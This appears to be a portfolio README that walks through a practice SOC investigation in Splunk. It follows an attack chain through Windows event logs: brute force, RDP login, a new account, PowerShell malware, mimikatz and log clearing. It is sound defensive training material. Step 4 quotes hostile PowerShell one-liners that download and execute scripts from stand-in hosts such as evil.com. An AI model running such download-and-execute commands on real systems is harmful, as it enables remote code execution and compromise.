# 🕵️ SOC Investigation Scenario — Brute Force to Malware Attack (Splunk)

## 📌 Project Overview

This project demonstrates a **real-world SOC investigation scenario** using sample Windows Security logs analyzed in Splunk.

The investigation simulates a **cyber attack chain**, starting from brute-force login attempts to malware execution and log clearing.

This project helped me understand:

* Log analysis using Splunk
* Detecting brute-force attacks
* Identifying unauthorized access
* Detecting PowerShell malware activity
* Recognizing credential dumping tools
* Understanding attacker behavior

---

# 🎯 Investigation Scenario

A security alert was triggered due to:

> **Multiple failed login attempts detected from a remote IP address.**

During investigation, the following attacker activities were identified:

1. Brute-force attack detected
2. Successful login achieved
3. New user account created
4. Malware downloaded using PowerShell
5. Credential dumping using mimikatz
6. Security logs cleared

---

# 🔎 Investigation Steps

## Step 1 — Detect Brute Force Attack

Query:

```
index=practice_index EventCode=4625
| stats count by src_ip
| sort - count
```

Findings:

* Suspicious IPs detected:

  * 192.168.1.10
  * 172.16.0.20

These IPs showed multiple failed login attempts.

---

## Step 2 — Identify Successful Login

Query:

```
index=practice_index EventCode=4624
| table _time Account_Name src_ip Logon_Type
```

Findings:

* Successful login detected
* RDP login identified using Logon Type 10
* Suspicious IP:

  * 10.0.0.5

---

## Step 3 — Detect User Creation (Persistence)

Query:

```
index=practice_index EventCode=4720
```

Findings:

* New user created:

  * hacker123

This indicates attacker persistence.

---

## Step 4 — Detect PowerShell Malware Activity

Query:

```
index=practice_index EventCode=4104
| table _time User ScriptBlockText
```

Findings:

Suspicious commands detected:

```
Invoke-WebRequest http://malware.com/payload.ps1

IEX (New-Object Net.WebClient).DownloadString('http://evil.com/shell.ps1')
```

These commands indicate malware download and execution.

---

## Step 5 — Detect Credential Dumping

Query:

```
index=practice_index EventCode=4688
| table User New_Process_Name Parent_Process_Name
```

Findings:

Suspicious process detected:

```
mimikatz.exe
```

Parent process:

```
powershell.exe
```

This indicates credential dumping activity.

---

## Step 6 — Detect Log Clearing (Defense Evasion)

Query:

```
index=practice_index EventCode=1102
```

Findings:

Logs cleared by:

```
Administrator
```

This indicates attacker attempted to hide traces.

---

# 🧠 Full Attack Timeline

```
Brute Force Attack (4625)
        ↓
Successful Login (4624)
        ↓
User Creation (4720)
        ↓
PowerShell Malware Execution (4104)
        ↓
Credential Dumping (4688)
        ↓
Log Clearing (1102)
```

---

# 🛠️ Tools Used

* Splunk SIEM
* Windows Security Logs
* PowerShell Logs

---

# 📊 Key Skills Demonstrated

* Log Analysis
* Threat Detection
* Incident Investigation
* Attack Timeline Analysis
* SIEM (Splunk) Usage

---

# 🎤 Interview Use Case

This project demonstrates my ability to:

* Investigate brute-force attacks
* Analyze Windows Security logs
* Detect malicious PowerShell activity
* Identify credential dumping tools
* Understand attacker behavior patterns

---
